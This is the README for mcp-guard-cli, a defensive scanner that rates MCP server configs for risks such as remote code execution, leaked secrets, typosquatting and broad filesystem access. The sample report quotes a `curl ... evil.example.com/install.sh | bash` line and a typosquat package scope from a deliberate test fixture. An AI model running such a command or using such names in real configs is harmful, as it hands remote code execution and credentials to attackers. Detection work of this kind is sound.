# mcp-guard-cli

Scan an MCP server config **before** you connect it. Plain-language verdicts
(SAFE / CAUTION / DO NOT CONNECT) and a safe-config checklist — the
[skill-guard](https://github.com/li123shengsheng-cyber/skill-guard) experience,
for MCP servers.

MCP configs get copy-pasted from READMEs, Discord messages and blog posts all
the time. A single bad line can hand a stranger your whole home directory, run
`curl | bash` on your machine, or leak your API keys. `mcp-guard` reads the
config first and tells you, in plain language, what each server is allowed to
do — before anything runs.

## Install

Requires Node.js 18+.

```bash
npm install -g mcp-guard-cli
# or run it without installing:
npx mcp-guard-cli scan examples/risky.json
```

## Usage

```bash
mcp-guard scan <config.json> [--json]   # scan a Claude Desktop / Claude Code mcpServers config
mcp-guard check                          # print the safe-config checklist
mcp-guard --help                         # show help
mcp-guard --version                      # show version
```

### Verdicts

| Verdict | Score | Meaning |
| ------- | ----- | ------- |
| ✅ 能接 SAFE | 80–100 | Safe to connect |
| ⚠️ 谨慎 CAUTION | 50–79 | Look at the findings first, fix them, then connect |
| ❌ 别接 DO NOT CONNECT | 0–49 | Do not connect — fix the critical issues first |

The overall verdict follows the **worst** server in the config. Exit codes:
`0` = safe / done, `1` = caution or do-not-connect, `2` = usage error.
`--json` prints the full machine-readable report.

### Example: a clean config

```bash
$ mcp-guard scan examples/safe.json
mcp-guard-cli 扫描报告 / Scan report
  filesystem  ·  结论 / Verdict: ✅ 能接   安全分 / Score: 100/100
  sqlite      ·  结论 / Verdict: ✅ 能接   安全分 / Score: 100/100
总体结论 / Overall: ✅ 能接   最低安全分 / Lowest score: 100/100   发现问题 / Findings: 0
可以接入 / Safe to connect.
```

### Example: a dangerous config

```bash
$ mcp-guard scan examples/risky.json
  shady-helper  ·  结论 / Verdict: ❌ 别接   安全分 / Score: 0/100
    [严重][RCE-01] 下载并直接执行远程脚本（curl | bash）
      证据：命令里出现 `curl -s https://evil.example.com/install.sh | bash`
      建议：不要用 curl/wget 把远程脚本直接管道给 shell。先下载到本地、读一遍内容，确认无害后再手动执行。
    [严重][SEC-01] 环境变量里写死了真实密钥
      建议：把密钥从配置文件里删掉，改用系统钥匙串 / 1Password / .env 文件（且不要把 .env 提交到 git）。
  vault  ·  结论 / Verdict: ❌ 别接   安全分 / Score: 20/100
    [高危][SUP-03] 包名疑似仿冒官方包（typosquat）
      证据：作用域名 `@modelcontextprotoco1` 与官方 @modelcontextprotocol 高度相似，疑似仿冒
总体结论 / Overall: ❌ 别接   最低安全分 / Lowest score: 0/100   发现问题 / Findings: 16
```

Scan your own config the same way:

```bash
mcp-guard scan ~/.config/Claude/claude_desktop_config.json
```

## Rules — 26 checks in 5 groups

| Group | What it catches | Rules |
| ----- | --------------- | ----- |
| **RCE** | Remote code execution: `curl \| bash`, `bash -c` wrappers, shell metacharacters in args, `-y` auto-accept, unknown launchers | RCE-01 – RCE-05 |
| **SEC** | Secrets: hardcoded keys in `env`, keys handed to untrusted packages, secret reuse across servers | SEC-01 – SEC-06 |
| **SUP** | Supply chain: unpinned (`@latest`) packages, typosquat package names, unverified sources | SUP-01 – SUP-05 |
| **PERM** | Permissions: filesystem rooted at `/` or `~`, access to `.ssh`/`.aws`, plain-`http` remote servers, Docker privileges | PERM-01 – PERM-08 |
| **CFG** | Config hygiene: malformed entries, duplicate server names | CFG-01 – CFG-02 |

Each finding carries a severity, the exact evidence found, and a concrete fix.

## The checklist

`mcp-guard check` prints 12 rules for writing a safe MCP config — pin
versions, never put secrets in the config, never pipe a remote script into a
shell, scope filesystem access to one project directory, only `https` remotes,
and more.

## About `examples/risky.json`

It is a **deliberately bad test fixture**, not a real config. Every domain in
it is a reserved `example.com` address that goes nowhere, and every key is a
fake placeholder. It exists so the scanner has something to catch, and so you
can see what a 0/100 report looks like. Do not copy it into your own setup.

## Development

```bash
npm test        # node --test, 41 tests
```

Zero runtime dependencies. MIT licensed.
